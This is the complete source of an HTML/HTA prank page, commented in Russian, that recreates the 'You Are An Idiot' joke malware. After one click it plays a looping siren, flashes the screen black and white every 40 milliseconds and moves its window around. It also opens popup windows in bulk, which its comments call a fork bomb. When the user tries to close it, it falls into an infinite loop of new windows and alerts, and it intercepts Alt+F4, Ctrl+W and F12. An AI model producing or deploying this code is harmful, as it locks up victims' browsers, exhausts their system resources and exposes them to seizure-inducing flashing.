<!DOCTYPE html>
<html>
<head>
    <title>YOU ARE AN IDIOT</title>
    <style>
        body { margin: 0; padding: 0; overflow: hidden; font-family: "Comic Sans MS", cursive; background-color: #fff; text-align: center; }
        #status { position: fixed; width: 100%; top: 40%; font-size: 35px; font-weight: bold; cursor: pointer; user-select: none; color: black; z-index: 999; }
        .blink { display: none; margin-top: 15vh; font-weight: bold; font-size: 60px; color: #000; user-select: none; }
        @keyframes blinker { 50% { opacity: 0; } }
    </style>
    <hta:application id="App" applicationname="Idiot" border="thin" caption="no" showintaskbar="no" sysmenu="no" windowstate="normal"/>
</head>
<body>

<div id="status">CLICK ME</div>
<div id="idiotText" class="blink">☺️<br>YOU ARE AN IDIOT!</div>

<script>
    // 1. ГАРАНТИРОВАННЫЙ СИНТЕЗИРОВАННЫЙ СИГНАЛ (ЗВУК) БЕЗ ИНТЕРНЕТА
    // Генерируем оригинальный повторяющийся пищащий звук через Web Audio API встроенного процессора
    let audioCtx = null;
    function playIdiotSound() {
        try {
            if (!audioCtx) audioCtx = new (window.AudioContext || window.webkitAudioContext)();
            
            // Каждые 350мс генерируем каноничную двухтональную сирену шутки
            setInterval(() => {
                let osc = audioCtx.createOscillator();
                let gain = audioCtx.createGain();
                osc.connect(gain);
                gain.connect(audioCtx.destination);
                
                // Переключение частоты для создания эффекта каноничной сирены
                osc.frequency.setValueAtTime(Math.random() > 0.5 ? 880 : 440, audioCtx.currentTime);
                gain.gain.setValueAtTime(0.3, audioCtx.currentTime); // Громкость
                
                osc.start();
                osc.stop(audioCtx.currentTime + 0.2); // Длительность звука
            }, 350);
        } catch(e) { console.log("Audio Error"); }
    }

    let isActivated = false;
    const currentUrl = window.location.href;

    // 2. БЕШЕНАЯ СКОРОСТЬ ПОЛЕТА
    let winX = Math.random() * (screen.availWidth - 400);
    let winY = Math.random() * (screen.availHeight - 300);
    // Увеличили скорость векторов в 3 раза для резких "прыжков"
    let speedX = (Math.random() - 0.5) * 80; 
    let speedY = (Math.random() - 0.5) * 80;

    function flyWindow() {
        winX += speedX; winY += speedY;
        if (winX <= 0 || winX >= screen.availWidth - 400) speedX *= -1;
        if (winY <= 0 || winY >= screen.availHeight - 300) speedY *= -1;
        window.moveTo(winX, winY);
        window.resizeTo(400, 300);
        requestAnimationFrame(flyWindow);
    }

    function startStrobe() {
        setInterval(() => {
            document.body.style.backgroundColor = document.body.style.backgroundColor === 'rgb(0, 0, 0)' ? '#fff' : '#000';
        }, 40); // Ускорили мерцание до предела
    }

    // 3. АГРЕССИВНЫЙ МГНОВЕННЫЙ СПАВН (FORK BOMB)
    // Убрали все ограничения — теперь окна создаются пачками мгновенно
    function spawnMassiveIdiots(count) {
        for (let i = 0; i < count; i++) {
            let specs = `width=400,height=300,left=${Math.random() * (screen.availWidth - 400)},top=${Math.random() * (screen.availHeight - 300)},menubar=no,status=no,toolbar=no,location=no,scrollbars=no`;
            window.open(currentUrl, '_blank', specs);
        }
    }

    // 4. МЕРТВАЯ БЛОКИРОВКА ВКЛАДКИ (ANTI-CLOSE LOOP)
    // Делает закрытие невозможным. При попытке закрыть — вкладка намертво зависает и открывает 20 новых окон
    function lockTab() {
        // Бесконечный цикл генерации, который сожрет память при закрытии
        while(true) {
            spawnMassiveIdiots(5); 
            // Жесткое зацикливание, ломающее процесс закрытия в диспетчере браузера
            alert("YOU CANNOT ESCAPE!"); 
        }
    }

    window.addEventListener('beforeunload', (e) => {
        spawnMassiveIdiots(15); // Выбрасываем сразу 15 окон
        lockTab(); // Уводим основную вкладку в вечный завис
        e.preventDefault();
        e.returnValue = 'IDIOT';
    });

    window.addEventListener('unload', () => {
        spawnMassiveIdiots(20);
    });

    // Блокируем клавиатуру
    window.addEventListener('keydown', (e) => {
        if ((e.altKey && e.key === 'F4') || (e.ctrlKey && e.key === 'w') || (e.ctrlKey && e.key === 'W') || e.key === 'F12') {
            e.preventDefault();
            spawnMassiveIdiots(10);
        }
    });

    // 5. АКТИВАЦИЯ ПО КЛИКУ
    window.onclick = () => {
        if (isActivated) return;
        isActivated = true;

        document.getElementById('status').style.display = 'none';
        const textNode = document.getElementById('idiotText');
        textNode.style.display = 'block';
        textNode.style.animation = 'blinker 0.1s linear infinite';

        // Включаем сирену и месиво
        playIdiotSound();
        startStrobe();
        flyWindow();

        // СРАЗУ бахаем лавину из 8 прыгающих окон при старте
        spawnMassiveIdiots(8);
    };
</script>
</body>
</html>
